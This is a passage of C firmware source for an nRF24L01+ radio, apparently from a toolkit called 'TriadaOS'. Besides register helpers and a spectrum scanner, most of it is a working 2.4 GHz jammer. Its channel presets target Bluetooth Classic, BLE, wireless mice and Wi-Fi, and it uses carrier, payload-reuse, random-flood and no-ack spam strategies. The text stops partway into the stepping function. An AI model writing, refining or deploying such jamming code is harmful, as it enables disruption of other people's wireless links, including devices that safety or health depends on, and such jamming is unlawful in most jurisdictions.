/* triada_nrf24_core.c - nRF24L01+ backend core for TriadaOS.
 *
 * Pure C11: every device access goes through the transport callbacks from
 * triada_nrf24.h (spi_txrx / ce_set / delay_us / micros), so this file
 * compiles both inside ESP-IDF and on the host (tests/triada_nrf24).
 *
 * Contents:
 *   - transport helpers (2-byte register w/r, commands, multi-byte writes)
 *   - probe / power-down / diag
 *   - RPD spectrum scan
 *   - jammer engine: CW, CW_REUSE (RF24 startConstCarrier), FLOOD,
 *     NOACK_SPAM (FAP style), presets + strategies, budgeted stepping
 *   - BLE advertising spam through raw nRF24 GFSK
 */

#include "triada_nrf24.h"

#include <stdio.h>
#include <string.h>

/* ==================================================================== */
/* Register map and commands                                            */
/* ==================================================================== */

#define NR_REG_CONFIG      0x00u
#define NR_REG_EN_AA       0x01u
#define NR_REG_EN_RXADDR   0x02u
#define NR_REG_SETUP_AW    0x03u
#define NR_REG_SETUP_RETR  0x04u
#define NR_REG_RF_CH       0x05u
#define NR_REG_RF_SETUP    0x06u
#define NR_REG_STATUS      0x07u
#define NR_REG_OBSERVE_TX  0x08u
#define NR_REG_RPD         0x09u
#define NR_REG_RX_ADDR_P0  0x0Au
#define NR_REG_TX_ADDR     0x10u
#define NR_REG_RX_PW_P0    0x11u
#define NR_REG_FIFO_STATUS 0x17u
#define NR_REG_DYNPD       0x1Cu
#define NR_REG_FEATURE     0x1Du

#define NR_CMD_R_REGISTER         0x00u
#define NR_CMD_W_REGISTER         0x20u
#define NR_CMD_W_TX_PAYLOAD       0xA0u
#define NR_CMD_W_TX_PAYLOAD_NOACK 0xB0u
#define NR_CMD_FLUSH_TX           0xE1u
#define NR_CMD_FLUSH_RX           0xE2u
#define NR_CMD_REUSE_TX_PL        0xE3u

/* RF_SETUP bits */
#define NR_RF_CONT_WAVE 0x80u
#define NR_RF_DR_LOW    0x20u /* 250 kbps */
#define NR_RF_PLL_LOCK  0x10u
#define NR_RF_DR_HIGH   0x08u /* 2 Mbps */
#define NR_RF_LNA_HCURR 0x01u

/* CONFIG bits */
#define NR_CFG_PRIM_RX 0x01u
#define NR_CFG_PWR_UP  0x02u
#define NR_CFG_EN_CRC  0x08u

/* STATUS bits */
#define NR_ST_RX_DR  0x40u
#define NR_ST_TX_DS  0x20u
#define NR_ST_MAX_RT 0x10u
#define NR_ST_TX_FULL 0x01u
#define NR_ST_CLEAR  (NR_ST_RX_DR | NR_ST_TX_DS | NR_ST_MAX_RT) /* 0x70 */

/* FIFO_STATUS bits */
#define NR_FIFO_TX_REUSE 0x40u
#define NR_FIFO_TX_FULL  0x20u
#define NR_FIFO_TX_EMPTY 0x10u

/* jamming range is 0..84; the chip itself covers 0..125 */
#define NR_CH_CHIP_MAX   125u
#define NR_CH_JAM_MAX     84u

/* timing (datasheet / RF24 practice) */
#define NR_T_PWR_UP_US       5000u /* standby-I -> standby-II */
#define NR_T_REUSE_ARM_US    1000u /* RF24 reUseTX() CE pulse */
#define NR_T_FIFO_DRAIN_US     60u /* one 32B frame headroom when FIFO full */
#define NR_T_FLOOD_TAIL_US    180u /* let the burst tail radiate before CE low */
#define NR_T_RPD_MIN_US       140u /* carrier detect settle */

/* stepping budget guard */
#define NR_STEP_HOP_CAP     20000u
/* statistical cost of one hop when micros() is not available (us):
 * one 2-byte RF_CH write plus transfer/PPL overhead */
#define NR_HOP_COST_US         20u

/* BLE constants */
#define NR_BLE_AA_LEN      4u  /* access address bytes in nRF24 order */
#define NR_BLE_ADV_CHS     3u
#define NR_BLE_PDU_MAX_LEN 30u /* payload = 2 hdr + 6 AdvA + <=24 AdvData <= 32 */

/* ==================================================================== */
/* Small helpers                                                        */
/* ==================================================================== */

static bool nr_xfer(const triada_nrf24_t* dev, const uint8_t* tx, uint8_t* rx, size_t len) {
    if (dev == NULL || dev->spi_txrx == NULL) {
        return false;
    }
    return dev->spi_txrx(dev->ctx, tx, rx, len);
}

/* Write one register: {W_REGISTER|reg, value} (2-byte transfer). */
static bool nr_wr_reg(const triada_nrf24_t* dev, uint8_t reg, uint8_t value) {
    const uint8_t tx[2] = {(uint8_t)(NR_CMD_W_REGISTER | (reg & 0x1Fu)), value};
    uint8_t rx[2];
    return nr_xfer(dev, tx, rx, 2u);
}

/* Read one register: {R_REGISTER|reg, 0xFF} -> rx[1]. */
static uint8_t nr_rd_reg(const triada_nrf24_t* dev, uint8_t reg) {
    const uint8_t tx[2] = {(uint8_t)(NR_CMD_R_REGISTER | (reg & 0x1Fu)), 0xFFu};
    uint8_t rx[2] = {0u, 0u};
    if (!nr_xfer(dev, tx, rx, 2u)) {
        return 0u;
    }
    return rx[1];
}

/* Single-byte command (FLUSH_TX / FLUSH_RX / REUSE_TX_PL). */
static bool nr_cmd(const triada_nrf24_t* dev, uint8_t command) {
    const uint8_t tx[1] = {command};
    uint8_t rx[1];
    return nr_xfer(dev, tx, rx, 1u);
}

/* Multi-byte register write (address registers, <= 5 bytes). */
static bool nr_wr_buf(const triada_nrf24_t* dev, uint8_t reg, const uint8_t* data, size_t len) {
    uint8_t tx[6];
    uint8_t rx[6];
    if (len > 5u) {
        len = 5u;
    }
    tx[0] = (uint8_t)(NR_CMD_W_REGISTER | (reg & 0x1Fu));
    memcpy(&tx[1], data, len);
    return nr_xfer(dev, tx, rx, len + 1u);
}

/* Payload write (W_TX_PAYLOAD / W_TX_PAYLOAD_NOACK, <= 32 bytes payload). */
static bool nr_wr_payload(const triada_nrf24_t* dev, uint8_t command, const uint8_t* data,
                          size_t len) {
    uint8_t tx[33];
    uint8_t rx[33];
    if (len > 32u) {
        len = 32u;
    }
    tx[0] = command;
    memcpy(&tx[1], data, len);
    return nr_xfer(dev, tx, rx, len + 1u);
}

static void nr_ce(triada_nrf24_t* dev, bool level) {
    if (dev->ce_set != NULL) {
        dev->ce_set(dev->ctx, level);
    }
    dev->ce_level = level;
}

static void nr_wait_us(const triada_nrf24_t* dev, uint32_t us) {
    if (dev->delay_us != NULL) {
        dev->delay_us(dev->ctx, us);
    }
}

/* xorshift32 PRNG - own implementation, never rand(). Never returns a zero
 * state (xorshift collapses to 0 and stays there). */
static uint32_t nr_rng_next(triada_nrf24_t* dev) {
    uint32_t x = dev->rng;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    if (x == 0u) {
        x = 0x9E3779B9u;
    }
    dev->rng = x;
    return x;
}

static void nr_rng_seed(triada_nrf24_t* dev) {
    /* Deterministic per device pointer, non-zero. */
    uint32_t seed = 0x1A2B3C4Du ^ (uint32_t)(size_t)dev;
    dev->rng = (seed != 0u) ? seed : 0x9E3779B9u;
}

static void nr_fill_random(triada_nrf24_t* dev, uint8_t* out, size_t len) {
    for (size_t i = 0; i < len; i++) {
        out[i] = (uint8_t)(nr_rng_next(dev) >> 16);
    }
}

/* data_rate 0=1M, 1=2M, 2=250k -> RF_SETUP DR bits. */
static uint8_t nr_rate_bits(uint8_t data_rate) {
    uint8_t v = 0u;
    if (data_rate == 1u) {
        v = NR_RF_DR_HIGH;
    } else if (data_rate >= 2u) {
        v = NR_RF_DR_LOW;
    }
    return v;
}

/* pa_level 0..3 -> RF_PWR bits (bits 2:1). */
static uint8_t nr_pa_bits(uint8_t pa_level) {
    return (uint8_t)((pa_level & 0x03u) << 1);
}

static uint8_t nr_rf_setup(uint8_t data_rate, uint8_t pa_level, bool cont_wave, bool lna) {
    uint8_t v = (uint8_t)(nr_rate_bits(data_rate) | nr_pa_bits(pa_level));
    if (cont_wave) {
        v = (uint8_t)(v | NR_RF_CONT_WAVE | NR_RF_PLL_LOCK);
    }
    if (lna) {
        v = (uint8_t)(v | NR_RF_LNA_HCURR);
    }
    return v;
}

static void nr_radio_stop(triada_nrf24_t* dev) {
    /* With CONT_WAVE + REUSE_TX_PL the chip ignores CE low; only PWR_UP=0
     * turns the carrier off, so CONFIG is written first (like the Momentum
     * port), then the CW bits are cleared. */
    (void)nr_wr_reg(dev, NR_REG_CONFIG, 0x00u);
    (void)nr_wr_reg(dev, NR_REG_RF_SETUP, 0x0Eu); /* 2 Mbps, PA max, CW off */
    nr_ce(dev, false);
    (void)nr_cmd(dev, NR_CMD_FLUSH_TX);
}

/* ==================================================================== */
/* Lifecycle / diagnostics                                              */
/* ==================================================================== */

bool triada_nrf24_init(triada_nrf24_t* dev, const triada_nrf24_transport_t* t) {
    if (dev == NULL || t == NULL || t->spi_txrx == NULL) {
        return false;
    }
    memset(dev, 0, sizeof(*dev));
    dev->ctx = t->ctx;
    dev->spi_txrx = t->spi_txrx;
    dev->ce_set = t->ce_set;
    dev->delay_us = t->delay_us;
    dev->micros = t->micros;
    dev->spectrum_rate = 0u; /* 1 Mbps default for RPD scans */
    nr_rng_seed(dev);
    return true;
}

bool triada_nrf24_probe(triada_nrf24_t* dev) {
    bool ok = false;
    if (dev == NULL || dev->spi_txrx == NULL) {
        return false;
    }
    nr_ce(dev, false);
    (void)nr_wr_reg(dev, NR_REG_CONFIG, NR_CFG_PWR_UP);
    nr_wait_us(dev, NR_T_PWR_UP_US);
    (void)nr_wr_reg(dev, NR_REG_RF_CH, 0x55u);
    if (nr_rd_reg(dev, NR_REG_RF_CH) == 0x55u) {
        (void)nr_wr_reg(dev, NR_REG_RF_CH, 0x2Au);
        ok = (nr_rd_reg(dev, NR_REG_RF_CH) == 0x2Au);
    }
    if (!ok) {
        (void)nr_wr_reg(dev, NR_REG_CONFIG, 0x00u);
        dev->ready = false;
        return false;
    }
    (void)nr_wr_reg(dev, NR_REG_CONFIG, 0x00u);
    dev->ready = true;
    return true;
}

void triada_nrf24_power_down(triada_nrf24_t* dev) {
    if (dev == NULL) {
        return;
    }
    nr_ce(dev, false);
    (void)nr_wr_reg(dev, NR_REG_CONFIG, 0x00u);
    dev->jamming = false;
    dev->spamming = false;
}

void triada_nrf24_diag(triada_nrf24_t* dev, char* out, size_t cap) {
    if (dev == NULL || out == NULL || cap == 0u) {
        return;
    }
    out[0] = '\0';
    if (dev->spi_txrx == NULL) {
        (void)snprintf(out, cap, "nrf24: no transport");
        return;
    }
    const uint8_t cfg = nr_rd_reg(dev, NR_REG_CONFIG);
    const uint8_t rf = nr_rd_reg(dev, NR_REG_RF_SETUP);
    const uint8_t ch = nr_rd_reg(dev, NR_REG_RF_CH);
    const uint8_t st = nr_rd_reg(dev, NR_REG_STATUS);
    const uint8_t fifo = nr_rd_reg(dev, NR_REG_FIFO_STATUS);
    const uint8_t obs = nr_rd_reg(dev, NR_REG_OBSERVE_TX);
    const uint8_t rpd = nr_rd_reg(dev, NR_REG_RPD);
    const uint8_t aa = nr_rd_reg(dev, NR_REG_EN_AA);
    const uint8_t feat = nr_rd_reg(dev, NR_REG_FEATURE);
    const uint8_t aw = nr_rd_reg(dev, NR_REG_SETUP_AW);
    (void)snprintf(out, cap,
                   "CFG=%02X RF=%02X CH=%u STA=%02X FIFO=%02X OBS=%02X RPD=%u AA=%02X "
                   "FEAT=%02X AW=%u CE=%u",
                   cfg, rf, (unsigned)ch, st, fifo, obs, (unsigned)(rpd & 0x01u), aa, feat,
                   (unsigned)aw, dev->ce_level ? 1u : 0u);
}

/* ==================================================================== */
/* Spectrum: RPD scan                                                   */
/* ==================================================================== */

void triada_nrf24_spectrum_set_rate(triada_nrf24_t* dev, uint8_t data_rate) {
    if (dev == NULL) {
        return;
    }
    dev->spectrum_rate = (data_rate > 2u) ? 2u : data_rate;
}

bool triada_nrf24_spectrum_scan(triada_nrf24_t* dev, uint8_t ch_start, uint8_t* out, size_t count,
                                uint16_t listen_us) {
    if (dev == NULL || dev->spi_txrx == NULL || out == NULL || count == 0u) {
        return false;
    }
    if (listen_us < NR_T_RPD_MIN_US) {
        listen_us = NR_T_RPD_MIN_US;
    }
    if (ch_start > NR_CH_CHIP_MAX) {
        return false;
    }
    if ((size_t)ch_start + count > (size_t)NR_CH_CHIP_MAX + 1u) {
        count = (size_t)NR_CH_CHIP_MAX + 1u - (size_t)ch_start;
    }

    /* RX mode (PRIM_RX|PWR_UP), CRC off, AutoAck off, RX settle >= 140 us per
     * channel, then RPD (reg 0x09 bit 0) is sampled with CE low. */
    nr_ce(dev, false);
    (void)nr_wr_reg(dev, NR_REG_CONFIG, (uint8_t)(NR_CFG_PWR_UP | NR_CFG_PRIM_RX));
    (void)nr_wr_reg(dev, NR_REG_EN_AA, 0x00u);
    (void)nr_wr_reg(dev, NR_REG_RF_SETUP, nr_rate_bits(dev->spectrum_rate));

    for (size_t i = 0u; i < count; i++) {
        const uint8_t ch = (uint8_t)(ch_start + (uint8_t)i);
        nr_ce(dev, false);
        (void)nr_wr_reg(dev, NR_REG_RF_CH, ch);
        nr_ce(dev, true);
        nr_wait_us(dev, listen_us);
        nr_ce(dev, false);
        out[i] = (uint8_t)(nr_rd_reg(dev, NR_REG_RPD) & 0x01u);
    }

    (void)nr_wr_reg(dev, NR_REG_CONFIG, 0x00u);
    return true;
}

/* ==================================================================== */
/* Jammer: presets, strategies                                          */
/* ==================================================================== */

/* BT Classic - 24-channel "broken" list (FAP/huuck style). */
static const uint8_t NR_CH_BT[24] = {32, 34, 46, 48, 50, 52, 0,  1,  2,  4,  6,  8,
                                     22, 24, 26, 28, 30, 74, 76, 78, 80, 82, 84, 86};
/* BLE data channels / mouse preset: even channels 2..80 (40). */
static const uint8_t NR_CH_EVEN[40] = {
    2,  4,  6,  8,  10, 12, 14, 16, 18, 20, 22, 24, 26, 28, 30, 32, 34, 36, 38, 40,
    42, 44, 46, 48, 50, 52, 54, 56, 58, 60, 62, 64, 66, 68, 70, 72, 74, 76, 78, 80};
/* BLE advertising: 2402/2426/2480 MHz. */
static const uint8_t NR_CH_BLE_ADV[3] = {2, 26, 80};
/* WiFi ch 1..13 centers (2412 + 5*(ch-1) MHz). */
static const uint8_t NR_CH_WIFI[13] = {12, 17, 22, 27, 32, 37, 42, 47, 52, 57, 62, 67, 72};

void triada_nrf_jam_defaults(triada_nrf_jam_cfg_t* cfg, triada_nrf_jam_preset_t preset) {
    if (cfg == NULL) {
        return;
    }
    if ((unsigned)preset >= (unsigned)TRIADA_NRF_JAM_PRESET_COUNT) {
        preset = TRIADA_NRF_JAM_BT_CLASSIC;
    }
    memset(cfg, 0, sizeof(*cfg));
    cfg->preset = preset;
    cfg->strategy = TRIADA_NRF_STRAT_AUTO;
    cfg->pa_level = 3u;  /* 0 dBm */
    cfg->data_rate = 1u; /* 2 Mbps */
    cfg->dwell_us = 0u;  /* max-speed spin */
    cfg->random_hop = false;
    cfg->burst_count = 6u;
    cfg->fixed_ch = 37u; /* 2437 MHz (WiFi ch 6 center) */
}

const char* triada_nrf_jam_preset_name(triada_nrf_jam_preset_t preset) {
    switch (preset) {
    case TRIADA_NRF_JAM_BT_CLASSIC:
        return "BT Classic";
    case TRIADA_NRF_JAM_BLE_DATA:
        return "BLE Data";
    case TRIADA_NRF_JAM_BLE_ADV:
        return "BLE Adv";
    case TRIADA_NRF_JAM_MOUSE:
        return "Mouse 2.4G";
    case TRIADA_NRF_JAM_FULL:
        return "Full 2.4";
    case TRIADA_NRF_JAM_WIFI:
        return "WiFi 2.4";
    case TRIADA_NRF_JAM_FIXED_CH:
        return "Fixed CH";
    default:
        return "?";
    }
}

const uint8_t* triada_nrf_jam_preset_channels(triada_nrf_jam_preset_t preset, size_t* count) {
    const uint8_t* list = NULL;
    size_t n = 0u;
    switch (preset) {
    case TRIADA_NRF_JAM_BT_CLASSIC:
        list = NR_CH_BT;
        n = sizeof(NR_CH_BT);
        break;
    case TRIADA_NRF_JAM_BLE_DATA:
    case TRIADA_NRF_JAM_MOUSE:
        list = NR_CH_EVEN;
        n = sizeof(NR_CH_EVEN);
        break;
    case TRIADA_NRF_JAM_BLE_ADV:
        list = NR_CH_BLE_ADV;
        n = sizeof(NR_CH_BLE_ADV);
        break;
    case TRIADA_NRF_JAM_WIFI:
        list = NR_CH_WIFI;
        n = sizeof(NR_CH_WIFI);
        break;
    case TRIADA_NRF_JAM_FULL:
    case TRIADA_NRF_JAM_FIXED_CH:
    default:
        /* FULL is generated 0..84 at start; FIXED_CH takes cfg.fixed_ch. */
        list = NULL;
        n = 0u;
        break;
    }
    if (count != NULL) {
        *count = n;
    }
    return list;
}

const char* triada_nrf_jam_strategy_name(triada_nrf_jam_strategy_t strategy) {
    switch (strategy) {
    case TRIADA_NRF_STRAT_AUTO:
        return "AUTO";
    case TRIADA_NRF_STRAT_CW:
        return "CW";
    case TRIADA_NRF_STRAT_CW_REUSE:
        return "CW_REUSE";
    case TRIADA_NRF_STRAT_FLOOD:
        return "FLOOD";
    case TRIADA_NRF_STRAT_NOACK_SPAM:
        return "NOACK_SPAM";
    default:
        return "?";
    }
}

/* AUTO resolution (documented in README): CW_REUSE fast sequential sweep for
 * everything except BLE_ADV, which gets NOACK_SPAM over the 3 adv channels. */
static triada_nrf_jam_strategy_t nr_auto_strategy(triada_nrf_jam_preset_t preset) {
    return (preset == TRIADA_NRF_JAM_BLE_ADV) ? TRIADA_NRF_STRAT_NOACK_SPAM
                                              : TRIADA_NRF_STRAT_CW_REUSE;
}

/* -------------------------------------------------------------------- */
/* Strategy start-up sequences                                          */
/* -------------------------------------------------------------------- */

/* CW (datasheet continuous carrier). CE is left HIGH, carrier on. */
static bool nr_jam_cw_start(triada_nrf24_t* dev, uint8_t ch) {
    nr_ce(dev, false);
    if (!nr_wr_reg(dev, NR_REG_CONFIG, NR_CFG_PWR_UP)) {
        return false;
    }
    nr_wait_us(dev, NR_T_PWR_UP_US);
    if (!nr_wr_reg(dev, NR_REG_EN_AA, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_RF_CH, ch)) {
        return false;
    }
    /* CONT_WAVE | PLL_LOCK | rate | PA (no LNA bit: pure datasheet CW) */
    if (!nr_wr_reg(dev, NR_REG_RF_SETUP, nr_rf_setup(dev->cfg.data_rate, dev->cfg.pa_level,
                                                    true, false))) {
        return false;
    }
    nr_ce(dev, true);
    return true;
}

/* CW_REUSE (RF24 startConstCarrier style): CW plus a 0xFF payload armed via
 * REUSE_TX_PL. CE is left HIGH with the carrier running. */
static bool nr_jam_cw_reuse_start(triada_nrf24_t* dev, uint8_t ch) {
    static const uint8_t addr_ff[5] = {0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu};
    static const uint8_t payload_ff[32] = {
        0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu,
        0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu,
        0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu, 0xFFu};

    nr_ce(dev, false);
    if (!nr_wr_reg(dev, NR_REG_CONFIG, NR_CFG_PWR_UP)) {
        return false;
    }
    nr_wait_us(dev, NR_T_PWR_UP_US);
    if (!nr_wr_reg(dev, NR_REG_EN_AA, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_SETUP_RETR, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_RF_CH, ch)) {
        return false;
    }
    /* CONT_WAVE | PLL_LOCK | rate | PA | LNA_HCURR (0x9F at 2M/PA max) */
    if (!nr_wr_reg(dev, NR_REG_RF_SETUP,
                   nr_rf_setup(dev->cfg.data_rate, dev->cfg.pa_level, true, true))) {
        return false;
    }
    if (!nr_wr_buf(dev, NR_REG_TX_ADDR, addr_ff, 5u)) {
        return false;
    }
    if (!nr_cmd(dev, NR_CMD_FLUSH_TX)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_STATUS, NR_ST_CLEAR)) {
        return false;
    }
    if (!nr_wr_payload(dev, NR_CMD_W_TX_PAYLOAD, payload_ff, sizeof(payload_ff))) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_RF_CH, ch)) {
        return false;
    }
    /* CE high: carrier/payload transmission starts. Then arm payload reuse
     * exactly like RF24::reUseTX(): CE low, clear MAX_RT, REUSE_TX_PL, CE high. */
    nr_ce(dev, true);
    nr_wait_us(dev, NR_T_REUSE_ARM_US);
    nr_ce(dev, false);
    if (!nr_wr_reg(dev, NR_REG_STATUS, NR_ST_MAX_RT)) {
        return false;
    }
    if (!nr_cmd(dev, NR_CMD_REUSE_TX_PL)) {
        return false;
    }
    nr_ce(dev, true);
    return true;
}

/* FLOOD bring-up: TX mode, 3-byte 0xE7E7E7 address, 32-byte fixed payload,
 * AutoAck/retry/dynamic features off. CE is left LOW; hops do the bursts. */
static bool nr_jam_flood_start(triada_nrf24_t* dev, uint8_t ch) {
    static const uint8_t addr_e7[3] = {0xE7u, 0xE7u, 0xE7u};

    nr_ce(dev, false);
    if (!nr_wr_reg(dev, NR_REG_CONFIG, NR_CFG_PWR_UP)) {
        return false;
    }
    nr_wait_us(dev, NR_T_PWR_UP_US);
    if (!nr_wr_reg(dev, NR_REG_EN_AA, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_SETUP_RETR, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_SETUP_AW, 0x01u)) { /* 3-byte address */
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_EN_RXADDR, 0x01u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_RF_SETUP,
                   nr_rf_setup(dev->cfg.data_rate, dev->cfg.pa_level, false, false))) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_DYNPD, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_FEATURE, 0x00u)) {
        return false;
    }
    if (!nr_wr_buf(dev, NR_REG_TX_ADDR, addr_e7, 3u)) {
        return false;
    }
    if (!nr_wr_buf(dev, NR_REG_RX_ADDR_P0, addr_e7, 3u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_RX_PW_P0, 32u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_STATUS, NR_ST_CLEAR)) {
        return false;
    }
    if (!nr_cmd(dev, NR_CMD_FLUSH_TX)) {
        return false;
    }
    return nr_wr_reg(dev, NR_REG_RF_CH, ch);
}

/* One FLOOD hop: retune and fire burst_count random 32-byte packets. */
static void nr_jam_flood_hop(triada_nrf24_t* dev, uint8_t ch) {
    uint8_t payload[32];
    unsigned guard = 0u;

    nr_ce(dev, false);
    (void)nr_cmd(dev, NR_CMD_FLUSH_TX);
    (void)nr_wr_reg(dev, NR_REG_RF_CH, ch);
    (void)nr_wr_reg(dev, NR_REG_STATUS, NR_ST_CLEAR);
    nr_ce(dev, true);

    for (uint8_t n = 0u; n < dev->cfg.burst_count; n++) {
        nr_fill_random(dev, payload, sizeof(payload));
        while ((nr_rd_reg(dev, NR_REG_FIFO_STATUS) & NR_FIFO_TX_FULL) != 0u) {
            /* FIFO full: let one 32-byte frame drain before the next push. */
            nr_wait_us(dev, NR_T_FIFO_DRAIN_US);
            if (++guard > 64u) {
                break;
            }
        }
        (void)nr_wr_payload(dev, NR_CMD_W_TX_PAYLOAD, payload, sizeof(payload));
    }
    nr_wait_us(dev, NR_T_FLOOD_TAIL_US);
    nr_ce(dev, false);
}

/* NOACK_SPAM bring-up (FAP style): 2-byte 0xFFFF address, dynamic payload +
 * NOACK enabled, TX powered, CE HIGH - packets are then streamed per hop. */
static bool nr_jam_noack_start(triada_nrf24_t* dev, uint8_t ch) {
    static const uint8_t addr_ff2[2] = {0xFFu, 0xFFu};

    nr_ce(dev, false);
    if (!nr_wr_reg(dev, NR_REG_CONFIG, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_STATUS, NR_ST_CLEAR)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_EN_AA, 0x00u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_DYNPD, 0x3Fu)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_FEATURE, 0x05u)) { /* EN_DPL | EN_DYN_ACK */
        return false;
    }
    if (!nr_cmd(dev, NR_CMD_FLUSH_TX)) {
        return false;
    }
    if (!nr_cmd(dev, NR_CMD_FLUSH_RX)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_SETUP_AW, 0x00u)) { /* illegal value trick: 2-byte address */
        return false;
    }
    if (!nr_wr_buf(dev, NR_REG_TX_ADDR, addr_ff2, 2u)) {
        return false;
    }
    if (!nr_wr_buf(dev, NR_REG_RX_ADDR_P0, addr_ff2, 2u)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_RF_CH, ch)) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_RF_SETUP,
                   nr_rf_setup(dev->cfg.data_rate, dev->cfg.pa_level, false, false))) {
        return false;
    }
    if (!nr_wr_reg(dev, NR_REG_CONFIG, NR_CFG_PWR_UP)) {
        return false;
    }
    nr_ce(dev, true);
    return true;
}

/* One NOACK_SPAM hop: retune and push one 2-byte NOACK packet. CE stays high. */
static void nr_jam_noack_hop(triada_nrf24_t* dev, uint8_t ch) {
    static const uint8_t noack_ff2[2] = {0xFFu, 0xFFu};
    (void)nr_wr_reg(dev, NR_REG_RF_CH, ch);
    (void)nr_wr_payload(dev, NR_CMD_W_TX_PAYLOAD_NOACK, noack_ff2, sizeof(noack_ff2));
    if (dev->cfg.dwell_us != 0u) {
        nr_wait_us(dev, dev->cfg.dwell_us);
    }
}

/* CW/CW_REUSE hop: the carrier stays on, only the synthesizer is retuned
 * (PLL re-locks in ~130 us). Dwell 0 = max-speed spin (broadband smear). */
static void nr_jam_cw_hop(triada_nrf24_t* dev, uint8_t ch) {
    (void)nr_wr_reg(dev, NR_REG_RF_CH, ch);
    if (dev->cfg.dwell_us != 0u) {
        nr_wait_us(dev, dev->cfg.dwell_us);
    }
}

/* Clamp the config and resolve the AUTO strategy into dev->cfg/dev->strategy. */
static void nr_jam_cfg_apply(triada_nrf24_t* dev, const triada_nrf_jam_cfg_t* cfg) {
    triada_nrf_jam_cfg_t c = *cfg;
    if ((unsigned)c.preset >= (unsigned)TRIADA_NRF_JAM_PRESET_COUNT) {
        c.preset = TRIADA_NRF_JAM_BT_CLASSIC;
    }
    if ((unsigned)c.strategy > (unsigned)TRIADA_NRF_STRAT_NOACK_SPAM) {
        c.strategy = TRIADA_NRF_STRAT_AUTO;
    }
    if (c.pa_level > 3u) {
        c.pa_level = 3u;
    }
    if (c.data_rate > 2u) {
        c.data_rate = 1u;
    }
    if (c.burst_count == 0u) {
        c.burst_count = 6u;
    } else if (c.burst_count > 32u) {
        c.burst_count = 32u;
    }
    if (c.fixed_ch > NR_CH_JAM_MAX) {
        c.fixed_ch = (uint8_t)NR_CH_JAM_MAX;
    }
    dev->cfg = c;
    dev->strategy = (c.strategy == TRIADA_NRF_STRAT_AUTO) ? nr_auto_strategy(c.preset)
                                                          : c.strategy;
    dev->spamming = false;
}

/* Bring the radio up on the given channel list with the strategy sequence. */
static bool nr_jam_begin(triada_nrf24_t* dev, const uint8_t* channels, size_t count) {
    dev->channels = channels;
    dev->channel_count = count;
    dev->ch_index = 0u;
    dev->hops = 0u;
    dev->sweeps = 0u;
    dev->current_channel = channels[0];
    nr_rng_seed(dev);

    bool ok = false;
    switch (dev->strategy) {
    case TRIADA_NRF_STRAT_CW:
        ok = nr_jam_cw_start(dev, dev->current_channel);
        break;
    case TRIADA_NRF_STRAT_CW_REUSE:
        ok = nr_jam_cw_reuse_start(dev, dev->current_channel);
        break;
    case TRIADA_NRF_STRAT_FLOOD:
        ok = nr_jam_flood_start(dev, dev->current_channel);
        break;
    case TRIADA_NRF_STRAT_NOACK_SPAM:
        ok = nr_jam_noack_start(dev, dev->current_channel);
        break;
    default:
        break;
    }
    if (!ok) {
        dev->jamming = false;
        return false;
    }
    dev->jamming = true;
    return true;
}

bool triada_nrf_jam_start(triada_nrf24_t* dev, const triada_nrf_jam_cfg_t* cfg) {
    if (dev == NULL || dev->spi_txrx == NULL || cfg == NULL) {
        return false;
    }
    nr_jam_cfg_apply(dev, cfg);

    /* Build the active channel set from the preset. */
    const uint8_t* channels = NULL;
    size_t count = 0u;
    switch (dev->cfg.preset) {
    case TRIADA_NRF_JAM_FIXED_CH:
        dev->channel_buf[0] = dev->cfg.fixed_ch;
        channels = dev->channel_buf;
        count = 1u;
        break;
    case TRIADA_NRF_JAM_FULL:
        for (size_t i = 0u; i < (size_t)NR_CH_JAM_MAX + 1u; i++) {
            dev->channel_buf[i] = (uint8_t)i;
        }
        channels = dev->channel_buf;
        count = (size_t)NR_CH_JAM_MAX + 1u;
        break;
    default:
        channels = triada_nrf_jam_preset_channels(dev->cfg.preset, &count);
        break;
    }
    if (channels == NULL || count == 0u) {
        return false;
    }
    return nr_jam_begin(dev, channels, count);
}

bool triada_nrf_jam_start_list(triada_nrf24_t* dev, const triada_nrf_jam_cfg_t* cfg,
                               const uint8_t* channels, size_t count) {
    if (dev == NULL || dev->spi_txrx == NULL || cfg == NULL || channels == NULL || count == 0u) {
        return false;
    }
    nr_jam_cfg_apply(dev, cfg);
    if (count > 128u) {
        count = 128u;
    }
    return nr_jam_begin(dev, channels, count);
}

/* Statistical per-hop cost used when micros() is unavailable. */
static uint32_t nr_hop_cost_us(const triada_nrf24_t* dev) {
    uint32_t cost = NR_HOP_COST_US + dev->cfg.dwell_us;
    if (dev->strategy == TRIADA_NRF_STRAT_FLOOD) {
        /* burst pushes + FIFO-full waits + 180 us tail */
        cost += 240u + (uint32_t)dev->cfg.burst_count * 30u;
    }
    return cost;
}

void triada_nrf_jam_step(triada_nrf24_t* dev, uint32_t budget_us) {
    if (dev == NULL || !dev->jamming || dev->spi_txrx == NULL || dev->channel_count == 0u) {
        return;
    }

